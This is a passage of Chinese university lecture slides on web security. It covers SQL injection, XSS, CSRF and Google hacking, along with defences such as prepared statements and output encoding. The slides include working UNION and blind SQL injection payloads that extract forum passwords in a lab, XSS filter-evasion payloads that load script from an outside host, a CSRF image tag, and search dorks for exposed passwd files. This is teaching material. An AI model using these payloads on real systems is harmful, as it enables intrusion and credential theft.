我的联系方式；邮件地址：M_PASSWORD



> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,sysobjects.name,null,syscolumns.name,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null from syscolumns,sysobjects where syscolumns.name like char(0x25)%2Bchar(0x70)%2Bchar(0x61)%2Bchar(0x73)%2Bchar(0x73)%2Bchar(0x25) and sysobjects.type=char(0x55) and sysobjects.id=syscolumns.id order by 2 desc--

<!-- slide: 81 -->

## SQL Injection：Case

- 猜测还有M_NAME一列。
- 最后查询出系统含有admin用户，其口令为admin。


Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer
地址栏显示同一内部教学论坛的 pop_profile.asp 查询。
用户资料：Admin

Microsoft VBScript 编译器错误 错误 '800a03f6'

缺少 'End'

/iisHelp/common/500-100.asp，行242

Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'

[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'union' 附近有语法错误。

/bbs/pop_profile.asp，行207
我的联系方式；邮件地址：admin


- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,m_name,null,m_password,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null from forum_members--

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,m_name,null,m_password,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null from forum_members--

<!-- slide: 82 -->

## 充分利用系统的错误提示信息；
充分利用union查询，这种方式几乎适合于所有的数据库类型，是最为普遍的一种暴库方法；
union时首先利用order by检查数据项，再用null做通配满足数据类型一致，注意使用union all；
充分利用系统回显，如果回显只能显示一项数据，那么对union之前的查询设置“不能满足的条件”，对union之后的语句采用order by调整显示的顺序；
结合系统表枚举表结构；
注意利用特殊方法来绕开系统的过滤，如char()绕开对’的过滤；
注意“加号”的URL编码；
注意考虑程序员的习惯，例如asp里程序员一般都会把’用’’代替，但是有时候会忽略数字项的注入漏洞。例如根据列名M_PASSWORD可以猜测出还有一列名为M_NAME

- 总结

<!-- slide: 83 -->

## 盲注入(Blind Injection)：如果系统屏蔽了详细的错误信息，那么对攻击者而言就是盲注入。

盲注入并非是全盲，可以充分利用系统的回显空间；例如前面的实例，对于有经验的攻击者，完全可以抛开那些错误信息直接注入。

如果连回显也没有（比如Mysql 4.0版本以下不支持UNION查询），那么就要利用在正确与错误之间，依然可以获取的1Bit的信息量；

- 如果看不到具体的错误信息：盲注入

<!-- slide: 84 -->

## and exists (select * from admin where id=1 and len(name)<10)，返回正常说明长度小于10，
and exists (select * from admin where id=1 and len(name)>5)，返回正常说明长度大于5，
and exists (select * from admin where id=1 and len(name)>7)，返回错误说明长度小于7，
……
and exists (select * from admin where id=1 and mid(password,1,1)>=’a’) , 返回正常说明密码第一个字符是英文（’0’=48,’a’=65,’A’=97），
and exists (select * from admin where id=1 and mid(password,1,1)<=’z’) ,返回正常说明密码第一个字符是小写英文（’0’=48,’a’=65,’A’=97），
and exists (select * from admin where id=1 and mid(password,1,1))<=’m’ ,返回错误说明密码第一个字符在n到z之间，
……
最好用工具，例如前面提到的Formbrute；
要利用数据库字符串处理函数如mid, len, left等等，不同数据库有差异，最好有速查手册。

- 二分法盲注入示例

<!-- slide: 85 -->

## 防范SQL注入:Secure SDLC

- 需求分析
- 设计
- 实现
- 测试
- 安全需求工程
- 设计安全
- 发布



- 安全编码
- 补丁管理
- 配置加固
- 软件黑盒测试
- 渗透性测试
- 代码安全审计
- 安全软件开发生命周期依然是Web安全的基石。
- 编码阶段：安全编码规范（输入验证、遵循安全SQL编码规范）
- 测试阶段：代码审计、SQL注入测试等，可手工也可以结合自动工具
- 部署阶段：数据库安全加固、Web应用防火墙、IDS/IPS

<!-- slide: 86 -->

## 安全编码

- 安全编码不难，真正困难的是如何做到全面安全，这需要良好的程序设计以及编码习惯。支离破碎的设计与随意混杂的编码难以开发出安全的系统。
- 各种语言与数据库的实际情况也有所区别，所以需要具体问题具体分析。
- 1.输入验证
- 数字型的输入必须是合法的数字；
- 字符型的输入中对’进行特殊处理；
- 验证所有的输入点，包括Get，Post，Cookie以及其他HTTP头；
- 2.使用符合规范的数据库访问语句
- 正确使用静态查询语句，如PreparedStatement


Microsoft · patterns & practices
Improving Web Application Security
Threats and Countermeasures
小字号 Foreword 署名无法清晰辨认。




Microsoft
WRITING SECURE CODE
2 Second Edition
Michael Howard and David LeBlanc
Practical strategies and techniques for secure application coding in a networked world
“Required reading at Microsoft.” — Bill Gates



<!-- slide: 87 -->

## PHP：magic_quotes_gpc

- 但是在上面的代码示范中，攻击者可以利用%2527绕过这项过滤。原因是服务器首先URL解码将%2527解码为%27，然后经过magic_quotes_gpc过滤时不做处理，最后在代码处又进行一次urldecode，%27被解码为’，从而绕开了PHP缺省的过滤机制。
- $magic_quotes_runtime = “on”;
- $url = urldecode($_REQUEST[‘url’]);
- $query = “INSERT INTO tbl_links (type, url) VALUES(1, ‘$url’)”;
- 高版本PHP缺省设置magic_quotes_gpc为打开，这样一切get,post,cookie中的’，’’，\，null都将被特殊处理为\’，\’’，\\，\0，可以防范大多数字符串SQL注入以及前面提到的空字节注入。

<!-- slide: 88 -->

## JSP：PreparedStatement

- 在JSP中要禁止使用Statement，如下的代码会导致SQL注入：
- Bubble
- String sql = “select * from Users where name=” + name; PreparedStatement pstmt = con.prepare(sql);
- String sql = “select * from product where cat=’?’ and price >’?’”PreparedStatement pstmt = con.prepare(sql);pstmt.setInt(1, request.getParameter(“cat”));pstmt.setString(2, request.getParameter(“price”));ResultSet rs = pstmt.executeQuery();
- Statement stmt = con.createStatement();
- stmt.executeUpdate("select * from Users where name=" + name);
- 应当全部使用PreparedStatement来防止SQL注入
- 但是在使用PreparedStatement，也要注意符合编码规范，如下的方法也会导致SQL注入：
- 安全
- 危险
- 危险

<!-- slide: 89 -->

## ASP.NET：SqlParameterCollection

- 在ASP.NET中要使用SqlParameterCollection来防止SQL注入：
- Bubble
- SqlDataAdapter myDataAdapter = new SqlDataAdapter( "SELECT au_lname, au_fname FROM Authors WHERE au_id = @au_id", connection); myCommand.SelectCommand.Parameters.Add("@au_id", SqlDbType.VarChar, 11);
- myCommand.SelectCommand.Parameters["@au_id"].Value = SSN.Text; myDataAdapter.Fill(userDataset);
- 总结：
- JSP实例中的setInt, setString，ASP.NET实例中的SlqDbType.VarChar都充分利用了语言本身提供的功能去进行强类型检查。而最早的ASP就缺乏这种机制，这也是为何ASP是最容易进行SQL注入的语言。

<!-- slide: 90 -->

## 数据库加固：最小权限原则

- 除了在代码设计开发阶段预防SQL注入外，对数据库进行加固也能够把攻击者所能造成的损失控制在一定范围内；
- 主要包括：
- 禁止将任何高权限帐户（例如sa，dba等等）用于应用程序数据库访问。更安全的方法是单独为应用创建有限访问帐户。
- 拒绝用户访问敏感的系统存储过程，如前面示例的xp_dirtree,xp_cmdshell等等；
- 限制用户所能够访问的数据库表；
- Bubble

<!-- slide: 91 -->

## 目录

- Web对象直接引用
- 二
- 三
- 四
- 恶意代码执行
- 一
- 背景
- 注入攻击
- 五
- 跨站脚本攻击
- 六
- Google Hack
- OWASP漏洞攻防
- 七

<!-- slide: 92 -->

## 跨站脚本：OWASP 2007 Top 1 and Top5

| A1 | 跨站脚本<br>Cross Site Scripting,简称为XSS | 如果Web应用没有对攻击者的输入进行适当的编码和过滤，就转发给其他用户的浏览器时，可能导致XSS漏洞。<br>攻击者可利用XSS在其他用户的浏览器中运行恶意脚本，偷窃用户的会话，或是偷偷模拟用户执行非法的操作； | 发帖子，发消息 |
|---|---|---|---|

- 脚本：
- Web浏览器可以执行HTML页面中嵌入的脚本命令，支持多种语言类型 (JavaScript, VBScript, ActiveX, etc.)，其中最主要的是JavaScript.
- <script>alert(document.cookie)</script>
- 跨站的含义：
- 攻击者制造恶意脚本，并通过Web服务器转发给普通用户客户端，在其浏览器中执行。
- 可能导致的攻击类型：
  - 盗取用户身份, 拒绝服务攻击, 篡改网页
  - 模拟用户身份发起请求或执行命令（及OWASP TOP 5 CSRF，在此一起介绍）
  - 蠕虫，等等……

> 备注：Xss：仍然是一种注入攻击

Csrf：伪造请求

<!-- slide: 93 -->

## 存储式XSS-攻击简介（Stored XSS）



- 1. 正常服务器信息
- 2. 服务器存储恶意代码
- 3. 用户浏览网页
- 4. 服务器将恶意代码返回给用户
- 5. 客户端浏览器执行恶意代码
- 攻击者
- 普通用户客户端
- Web服务器
- 在论坛发帖子：
- 免费获取Q币！！！
- <script>恶意代码</script>
- 重要通知
- Re:沙发！！
- Re:地板？
- Re:地下室沙发……
- Re:地下室地板-_-!!
- Re：免费获取Q币！！！
- 内容：
- <script>恶意代码</script>
- Re:谁又发垃圾广告啦？
- 恶意代码
- 执行！
- 2
- 1
- 3
- 4
- 5
Web系统逐渐成为企业安全边界之一：原示意分网络层及应用层；网络层包括防火墙、加固OS、Web服务器、应用服务器，应用层为定制的应用程序，右侧为数据库、历史遗留系统、Web Services、文件目录、人力系统、计费系统。图示应用层攻击跨过网络层防护，表明仅使用防火墙、SSL、IDS等网络层措施无法阻止或检测应用层攻击。

<!-- slide: 94 -->

## 存储式XSS攻击实验

- Step 1.以test用户登录论坛发表新帖子，内容如下：
- <script>alert(‘hello’)</script>
- 学员练习
- 3Min


屏幕大小：800×600
格式：工具栏（B、斜体、U等）；字体；3；黑色
主题：aaa
内容：
```html
<script>alert('hello')</script>
```
* HTML代码关闭
* 论坛代码开启
模式：基本
显示个人签名（选中）
[发表新帖子] [预览] [全部清除]



<!-- slide: 95 -->

## 存储式XSS攻击实验

- Step 2.以admin用户登录论坛浏览刚才那个新帖子。


Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer
页面：SIEMENS；主页 | 个人资料 | 会员注册 | 最新帖子 | 发贴排行 | 搜索 | 帮助
欢迎你，admin　登出
管理选项
Microsoft Internet Explorer 弹窗：hello；[OK]。


- 恶意代码
- 执行！

<!-- slide: 96 -->

## 反射XSS-攻击简介（Reflected XSS）

- 浏览器
- 浏览器
- Outlook
- 正常访问
- 恶意代码隐藏在链接中
- “reflected”
- 代码
- 1
- From:
- 攻击者
- To:
- 用户
- 免费赠送Q币！！！
- CLICK HERE
- 恶意代码
- 安全上下文:
- 目标站点
- 普通合法会话
- 安全上下文:
- 目标站点
Web系统逐渐成为企业安全边界之一：原示意分网络层及应用层；网络层包括防火墙、加固OS、Web服务器、应用服务器，应用层为定制的应用程序，右侧为数据库、历史遗留系统、Web Services、文件目录、人力系统、计费系统。图示应用层攻击跨过网络层防护，表明仅使用防火墙、SSL、IDS等网络层措施无法阻止或检测应用层攻击。
- 攻击者
- Web服务器
- 普通用户客户端

- 1
- 2
- 3
- 4
- 5
- 恶意代码
- 执行！

<!-- slide: 97 -->

- 案例：
- bank.com支持通过保留cookie自动登录的功能，这样在cookie有效期内，用户访问bank.com就会以他们上次在此主机登录的用户名自动登录（例如Gmail的Remember me on this computer）。
- 另外，bank.com上有个链接可以通过get直接给指定对象转账，例如：
- http://bank.com/transfer.do?acct=Alice&amout=1，只要Bob登录并访问这个链接，就会自动向Alice转账1元。
- 现在Alice发送给Bob一份邮件，里面嵌入如下的图像标签：
- <img src="http://bank.com/transfer.do?acct=Alice&amount=100" width=“0" height=“0" border="0">
- 当Bob打开邮件时，他不知道这个恶意的HTML标签已经从他账户里转账100元到Alice。

<!-- slide: 98 -->

## XSS包括两种类型：

存储式XSS：恶意代码持久保存在服务器上。
反射式XSS：恶意代码不保留在服务器上，而是通过其他形式实时通过服务器反射给普通用户。需要用户交互。

XSS漏洞可利用的标志就是“Hello!”，一旦示意代码可以在用户的浏览器中执行，其后可实现的攻击行为与来源是存储还是反射无关。可以利用XSS发起CSRF攻击或盗取用户身份。

- 总结

<!-- slide: 99 -->

## Samy Worm

- 2005年10月5日是XSS攻击里程碑式的一天：Samy Kamkar释放了XSS历史上的首个蠕虫。
- 过程简介  ：
- Samy在自己的个人介绍中嵌入一段CSRF攻击代码；
- 某用户查看Samy的个人介绍，恶意代码在其浏览器中执行；
- 首先，代码发起XMLHTTP请求，Get到此用户的修改个人信息页面，获取必要的信息；
- 代码保留这些必要的信息，同时用代码本身覆盖此用户的个人介绍，最后利用XMLHTTP完成修改；
- 此用户的个人介绍中被嵌入了该段代码。进而可以传染给其他人。


MySpace 旧版 Mail Center / Friend Request Manager 页面。可见 I graduated in: State / Year / GO；好友申请列表各条目有 Approve、Deny、Send Message 按钮。红箭头指向页面顶部遮挡的地址与内容、好友申请计数、列表及头像。可辨红色标注：BACK URL、LINK、SHE WANTS ME。部分其他红字不可靠，未补写。姓名和头像不复制。


- 作者本人提供了详细的技术细节讲解，见http://namb.la/popular/tech.html

<!-- slide: 100 -->

## Samy Worms

- 其指数级的传播速度为Internet历史蠕虫之冠。

| 估计时间 | 估计感染数量 |
|---|---|
| 2005年10月5日 0点35分 | 0（病毒开始传播） |
| 2005年10月5日 1点30分 | 1 |
| 2005年10月5日 8点35分 | 222 |
| 2005年10月5日 9点30分 | 481 |
| 2005年10月5日 10点30分 | 1006 |
| 2005年10月5日 13点30分 | 8803 |
| 2005年10月5日 18点20分 | 919514 |
| 2005年10月5日 18点24分 | 1008261 |
| 2005年10月5日 19点05分 | MySpace关闭 |

- Samy蠕虫：
- 利用Myspace社区XSS漏洞，通过CSRF攻击方式传播；
- 传播速度如右表所示：
- 对比：
- Internet著名蠕虫24小时内传播数

<!-- slide: 101 -->

## 2007-9-27：新发现的XSS站点

- Bubble


XSS Archive | Famous and Government Websites | XSSed.com - Microsoft Internet Explorer
Columns: Date, Author, Domain, R, S, F, PR, Category, Mirror.
所有可见日期均为27/09/07。历史档案列表（非当前漏洞验证）：

| Author | Domain | PR | Category |
|---|---|---:|---|
| st@rext | www.ferizli.gov.tr | 6767797 | Redirect |
| st@rext | gulagac.meb.gov.tr | 2126 | Redirect |
| st@rext | www.antalyasm.gov.tr | 656638 | Redirect |
| st@rext | gumushanegsim.gov.tr | 7484622 | Redirect |
| st@rext | develi.meb.gov.tr | 2126 | Redirect |
| kusomiso.com | webftp.dreamhost.com | 3384 | XSS |
| st@rext | www.zoneedit.com | 21897 | XSS |
| st@rext | www.zoneedit.com | 21897 | XSS |
| st@rext | republican.assembly.ca.gov | 1330 | XSS |
| Narcoticxs | www.toshiba.com | 4394 | Redirect |
| Narcoticxs | www.fmis.army.mil | 5402 | XSS |
| st@rext | askgeorge.wa.gov | 6802 | XSS |
| st@rext | www.courts.wa.gov | 6802 | XSS |
| kusomiso.com | www.excite.co.jp | 618 | Redirect |
| BackDoor | www.eastdevon.gov.uk | 625923 | XSS |
| Narcoticxs | search.nlm.nih.gov | 404 | XSS |
| Narcoticxs | www.nytimes.com | 214 | XSS |
| Narcoticxs | jobsearch.studentjobs.gov | 262060 | XSS |
| Narcoticxs | jobsearch.studentjobs.gov | 262060 | XSS |
| Narcoticxs | my.studentjobs.gov | 262060 | XSS |
| kusomiso.com | www.exblog.jp | 701 | XSS |
| www.r3t.n3t.nl | jondaryan.qld.gov.au | 8767 | XSS |
| UberOn | forums.cnet.com | 169 | XSS |
| kusomiso.com | support.apple.com | 84 | XSS |
| UberOn | usgovinfo.about.com | 115 | XSS |
| UberOn | environment.about.com | 115 | XSS |
| UberOn | graphicsoft.about.com | 115 | XSS |

各项 S 为星号、F 为红叉、Mirror 显示 mirror；部分 R 列有 R 标记。



<!-- slide: 102 -->

## XSS防范措施：SSDLC

- 需求分析
- 设计
- 实现
- 测试
- 安全需求工程
- 设计安全
- 发布



- 安全编码
- 补丁管理
- 配置加固
- 软件黑盒测试
- 渗透性测试
- 代码安全审计
- 安全软件开发生命周期依然是Web安全的基石。
- 编码阶段：输入过滤、输入编码、输出过滤、输出编码
- 测试阶段：代码审计、XSS测试等，可手工也可以结合自动工具
- 部署阶段：IDS/IPS、Web应用防火墙、客户端浏览器安全加固

<!-- slide: 103 -->

## 编码阶段防范措施

- 统一输入处理并不能完全考虑到输出语境的不同，例如有时会输出为文本文件，经过html编码的语句在文本文件中会出现乱码；
- 而且可能存在其他来源的数据，例如其他接口系统，历史残留数据等，无法通过输入处理解决。
- 在不允许html执行的语境中，采用编码是相对安全的解决方法。但是如果输入被用于构造javascript语句，html编码则无法解决问题。
- 当您需要允许少数的html标签子集时，只能采用过滤的方法。
- 但是由于HTML的复杂性以及浏览器的松散解释特性，攻击者常常可以找到绕过过滤的方法。
- Bubble
- 在设计开发阶段就考虑XSS问题，是最有效的防范办法；

Web系统逐渐成为企业安全边界之一：原示意分网络层及应用层；网络层包括防火墙、加固OS、Web服务器、应用服务器，应用层为定制的应用程序，右侧为数据库、历史遗留系统、Web Services、文件目录、人力系统、计费系统。图示应用层攻击跨过网络层防护，表明仅使用防火墙、SSL、IDS等网络层措施无法阻止或检测应用层攻击。

- 输出是XSS最终生效的地方，因此在此处理是最全面的。
- 但输出往往需要开发者逐个处理，因此非常繁琐，一旦开发者疏忽，就容易造成漏洞。
- 输入编码
- 输入过滤
- 输出编码
- 输出过滤
- 编码：直接将HTML标签最关键的字符<>&编码为&lt;&gt;&amp;
- 过滤：将script,style,iframe,onmouseover等有害字符串去掉，但是保留<>&，因为需要有限地支持一些基本的标签
- 各种方法都有优劣之处，防范XSS的真正挑战在于全面。

<!-- slide: 104 -->

## 如果只采用过滤，很难考虑完备：

- 过滤是最低效的方法

| <SCRIPT>alert("XSS");</SCRIPT> |
|---|
| <SCRIPT SRC=http://bsp.com/xss.js></SCRIPT> |
| <IMG SRC=JaVaScRiPt:alert(&quot;XSS&quot;)> |
| ¼script¾alert(¢XSS¢)¼/script¾ |
| <IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116; |
| &#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;> |
| <STYLE>@import'http://bsp.com/xss.css';</STYLE> |
| <EMBED SRC=http://bsp.com/xss.swf AllowScriptAccess="always"></EMBED> |
| 更多实例可见：http://ha.ckers.org/xss.html |

- 综合起来有 91种HTML标签,十多种编码方式,数种对象类型…
- MySpace采用的过滤

<!-- slide: 105 -->

## 防范措施总结

- 一.过滤：
- 有时候过滤会导致意外的结果，例如alice’s 变成了alices。
- 有时候需要多次过滤，例如<scrip<script>t>过滤掉<script>后还是<script>。
- 需要注意多个过滤器的先后次序。当多个过滤器一起生效时，有可能后进行的过滤导致前面的过滤失效。例如过滤器1要过滤ABC，过滤器2要过滤DEF，那么ABDEFC在依次通过1，2过滤器后变成了ABC，这样相当于绕开过滤器1。
- 二.输入编码：
- 输入编码往往可以有全局的解决方案，从设计的角度来看，这是最佳的。
- 一旦数据已经入库，就难以用输出编码处理。
- 三.输出编码：
- 输出编码有助于开发者细粒度控制输出，但也导致了工作量的增加。
- 输出编码可以解决输入编码无法处理的已入库数据。
- 四.用户安全加固：
- 小心点击来源不明的URL。
- 对浏览器进行安全加固，例如禁止ActiveX。
- 永远不要点击自动登录信息！

<!-- slide: 106 -->

## 永远不要开启自动登录！！

- 您可以从http://www.gnucitizen.org/blog/google-gmail-e-mail-hijack-technique/看到一次攻击（只要您曾经开启了gmail的自动登录功能,该攻击就会导致您的私人信件被自动转发到攻击者的信箱，持续到2007年9月有效）


Welcome to Gmail - Microsoft Internet Explorer

Gmail by Google BETA
Welcome to Gmail
A Google approach to email.

Gmail is a new kind of webmail, built on the idea that email can be more intuitive, efficient, and useful. And maybe even fun. After all, Gmail has:

**Fast search**
Use Google search to find the exact message you want, no matter when it was sent or received.

**Lots of space**
Over 2906.342745 megabytes (and counting) of free storage so you'll never need to delete another message.

**Chat right inside Gmail**
It's just one click to chat with the people you already email. You can even save your chats in your Gmail account. Learn more

Sign in to Gmail with your Google Account
Username: [blank]
Password: [blank]
Remember me on this computer.
Sign in
I cannot access my account


- 永远不要选中这个！

<!-- slide: 107 -->

## 目录

- Web对象直接引用
- 二
- 三
- 四
- 恶意代码执行
- 一
- 背景
- 注入攻击
- 五
- 跨站脚本攻击
- 六
- Google Hack
- OWASP漏洞攻防
- 七

<!-- slide: 108 -->

## 传统Hack方式：已知目标站点，寻找漏洞攻击
Google Hack：已知漏洞，寻找目标站点

- Google: 黑客的朋友
- Google Hack


Google s3a|2ch - Microsoft Internet Explorer
Google 搜索页的 Hacker / leetspeak 语言风格；地址栏显示 `http://www.google.com/custom?hl=xx-hacker`。搜索按钮 z34r<|-|；底部 900913 |-|0|V|3 - 4|| 480u7 Google；©2007 Google。




SYNGRESS
Google Hacking FOR PENETRATION TESTERS
Johnny Long
Foreword by Ed Skoudis

Explore the Dark Side of Googling
- Morph Google from "Directory Assistance Please" into a Rig Mounted Pneumatic Rock Drill
- See How Bad Guys Use Perlscans, CGI Scans, and Web Server Fingerprinting to Stroll in the Back Door of Your Enterprise
- Slam the Door on Malicious Google Hacks That Expose Your Organization's Information Caches, Firewalls, IDS Logs, and Password Databases

封面引语：Understanding the adversary mindset is an important element in designing and developing effective protective strategies. — Amit Yoran, Former Director of the National Cyber Security Division, Department of Homeland Security.


- 前面的PPT中
- 已经两次用到了
- Google Hack

<!-- slide: 109 -->

## Google搜索关键字（一）

| 关键字 | 含义 | 示例 |
|---|---|---|
| + | 强制搜索某通用词汇（缺省Google会忽略通用词汇，如where, how, 1, 2, a, b） | Star Wars Episode +I |
| - | 排除含有此关键词的网页 | vBulletin 2.3.0 -vulnerability |
| ~ | 搜索同义词 | Tomcat ~attack可以搜索出hack |
| . | 单字符通配 | Index of..etc 可以匹配index of /etc |
| * | 单词匹配 |  |
| “” | 强制匹配一段字符串 | “vBulletin 2.3.0” |

<!-- slide: 110 -->

## Google搜索关键字（二）

| 关键字 | 含义 | 示例 |
|---|---|---|
| (all)intext | 把网页中的正文内容中的某个字符做为搜索条件 |  |
| (all)intitle | 搜索网页标题中是否有我们所要找的字符 | intitle:”Index of” |
| (all)inurl | 搜索指定的字符是否存在于URL中 | 查看是否有admin链接<br>inurl:admin |
| site | 返回所有指定站点有关的URL | 查看sina.com.cn是否有asp<br>site:sina.com.cn filetype:asp |
| filetype | 搜索指定类型的文件，也可以用ext |  |
|  |  |  |

- 注意：这些关键字必须小写

<!-- slide: 111 -->

## intitle: “Index of..etc” passwd

历史教学截图：Google搜索结果显示多个公开目录 Index of /etc/ 与 passwd 文件；第二个 Internet Explorer 窗口显示某服务器的 /etc/ 目录，条目有 miva.conf、miva.conf-dist、miva.conf-dist.BSDi、miva.conf.BSDi、passwd、passwd.old、protocols、pwd.db、relayers 及 resolv.conf（末尾部分遮挡）。前景窗打开历史 passwd 文件，显示冒号分隔的账户、密码散列、UID、GID、账户说明、主目录及登录/邮件字段。可见真实密码散列与个人账户资料，出于保护隐私不将这些凭据复制到检索库。

<!-- slide: 112 -->

## “Microsoft-IIS/5.0 server at” -google



Google 中文历史查询结果约449项（0.22秒），显示 Microsoft-IIS/5.0 Server at 的索引页示例。前景 Internet Explorer 窗口标题 Index of /crystal17，当时的目录条目：
|名称|修改时间|大小|
|---|---|---|
| dinner24/ |25-Apr-2004 18:12|-|
| domino/ |25-Apr-2004 17:51|-|
| open22/ |23-Apr-2004 20:04|-|
| racing.html |23-Apr-2004 21:28|2.9K|
| sm_brain.jpg |23-Apr-2004 19:34|2.6K|
页脚 Microsoft-IIS/5.0 Server ... Port 80。
背景还可见 Index of /Daemon、Index of /utilidades。



<!-- slide: 113 -->

## confidential nokia siemens filetype:pdf

历史 Google 搜索结果展示公开索引到标为 Confidential 的 PDF，约33,500项。可见结果：Nokia Siemens Networks Confidential、Q2 result slides、Q2 result slides in Finnish tuloskalvot。前景 Adobe Acrobat 打开 FMC_executive_presentation_final.pdf，第5/12页，标题 Embrace convergence；中间环状图文字 Presence、Messaging、Conferencing、Group management、Mobile TV、Mobile gaming、File sharing、Mobile music。页脚 FNO = Fixed Network Operator; MNO = Mobile Network ...（裁断）、Confidential、© Nokia Siemens Networks。

<!-- slide: 114 -->

## intitle:”Index.of” intext:asp



历史 Google 搜索结果显示 ASP 目录索引，约138,000项（0.31秒）。结果标题 Index of - ASP ListPics、Index of /books/ASP、Index of /.../luntan/_vti_cnf。前景目录窗口列出：
|名称|日期|大小|
|---|---|---|
| Parent Directory |09-Jul-2004 12:34|-|
| ANNOUNCE.ASP |09-Jul-2004 12:34|8k|
| Boardhelp.asp |09-Jul-2004 12:34|8k|
| BuyPost.asp |09-Jul-2004 12:34|3k|
| CONN.ASP |09-Jul-2004 12:34|1k|
| ChkReg.asp |09-Jul-2004 12:34|3k|
背景可见 Forum_admin.css、LOGIN.ASP、LOGOUT.ASP、Query.asp、SaveReAnnounce.asp、SaveditAnnounce.asp。


- 源代码泄露！

<!-- slide: 115 -->

## 自动化Google Hack

- 只需要编码1小时就可以造出下面的工具：
- 1分钟26秒内发现
- 500个漏洞站点


Exploit Hunter
Tabs: Results, Exploit Modules, Log, Settings; Search.
Results table headers: URL, Description.
URL左半部分由原截图黑块主动遮盖，保留该遮挡不尝试还原。多行描述 SQL Server Identified；另有两行 Microsoft Access Database Identified。底部 Statusbar。此图展示历史安全扫描器的识别结果，而非实时测试结果。



<!-- slide: 116 -->

## Google Hack的里程碑：Santy



This site is defaced!!! - Mozilla Firefox

This site is defaced!!!

NeverEverNoSanity WebWorm generation 25.

原图网址被主动模糊，黑色网页背景、红色标题与正文。


- Santy蠕虫利用了当时一个普遍使用的phpBB开源论坛中的漏洞。该漏洞允许攻击者往服务器上传任意脚本；
- 发现一个漏洞web站点后，自动利用漏洞上载蠕虫脚本(perl)，并以Linux缺省perl引擎的支持下启动；
- 利用Google搜索下一个漏洞站点……
- 2004年12月20日
- 注：Santy利用的PhpBB漏洞即为在前面讲PHP防范SQL注入的时候的举例）

<!-- slide: 117 -->

## Santy代码片段

- 蠕虫搜索google采用的Viewtopic.php后跟上一个随机数值串 (例如：1414414=5858583)
- 由此保证每次搜索结果不同
原图展示截断的 Perl 代码片段：变量 $startURL 构造 Google 搜索地址，使用 num=100、hl=en、lr=&as_qdr=all 等参数；高亮的是对 viewtopic.php 位置的搜索条件；调用 $ts[int(rand(@ts))] 和 int(rand(30000))。这是历史 WebWorm 搜索代码的一小段，首尾已裁切，不重建缺失代码。


Encoding Type: URL

`allinurl: "viewtopic.php"`



<!-- slide: 118 -->

## 最后Google被迫关闭了此搜索



403 Forbidden. Google Error.

We're sorry...

... but we can't process your request right now. A computer virus or spyware application is sending us automated requests, and it appears that your computer or network has been infected.

We'll restore your access as quickly as possible, so try again soon. In the meantime, you might want to run a virus checker or spyware remover to make sure that your computer is free of viruses and other spurious software.

We apologize for the inconvenience, and hope we'll see you again on Google.



<!-- slide: 119 -->

## 但是还有其他手段绕开Google过滤

Results 1 - 10 of about 791 for `allinurl: "view topic.php"`.
Results 1 - 10 of about 4,040 for `inurl: "viewtopic" Powered by phpBB`.
Results 1 - 10 of about 6,000 for `inurl: "viewtopic" inurl:".php"`.


`"inurl:viewtopic.php?t=$numero";` spyb…

isc.sans.org/diary.php?date=2004-12-25（右侧截断）。


- Google识别空格吗？
- Viewtopic本身也可能是其他网站.  增加 phpBB的脚注，结果更正确
- Viewtopic.php 也可以用 viewtopic和php代替

<!-- slide: 120 -->



Google Hacking Database (GHDB).

Entries by Category：Error Messages (50), Files containing juicy info (125), Files containing passwords (73), Files containing usernames (13), Footholds (5), Pages containing login portals (46), Pages containing network or vulnerability data (14), Sensitive Directories (27), Sensitive Online Shopping Info (3), Various Online Devices (17), Vulnerable Files (25), Vulnerable Servers (28), Web Server Detection (37).

网站介绍以公开搜索结果中可能意外暴露的错误信息、账户信息、敏感目录、网络数据、设备及漏洞为例，说明公开信息泄露风险。

导航：Home, Who's Johnny?, Search Engine, Hacking Forum, downloads, Google Hacking Database (GHDB), photos/art, web links, search。


- 其他Google Hacker干什么？

<!-- slide: 121 -->

10 most popular entries / 10 most recent entries。历史教学示例列出文件索引、访问拒绝错误信息、用户文件、主列表、管理数据库、语法错误、口令列表、SQL 错误、备份目录、配置文件等类型；近期条目示例涉及 HTTP 对象未找到、网络服务、文件管理器、Webmail、HTTP 404、目录列表、服务器软件识别等类别。
- 其他Google Hacker干什么？

<!-- slide: 122 -->

- 结束语：Web Everywhere
- 创建一个如下内容的文件，保存为temp.asx，然后打开
- <ASX VERSION="3.0">
- <PARAM name="HTMLView" value="http://www.baidu.com"/>
- <ENTRY>
- <REF href="http://www.baidu.com/img/logo.gif"/>
- </ENTRY>
- </ASX>
Windows Media Player 窗口显示百度主页，标题 poc01，状态 Stopped。左侧 Now Playing、Media Guide、Copy from CD、Media Library、Radio。百度导航：新闻、网页、贴吧、知道、MP3、图片；百度一下、帮助、高级。
- 您的确可以在mediaplayer里上网

<!-- slide: 123 -->

- <number>
- 谢  谢！
- 华南理工大学 计算机科学与工程学院
- 广州市番禺区大学城华南理工大学
- 邮编：510006
- 电子邮件：nieyongwei@scut.edu.cn
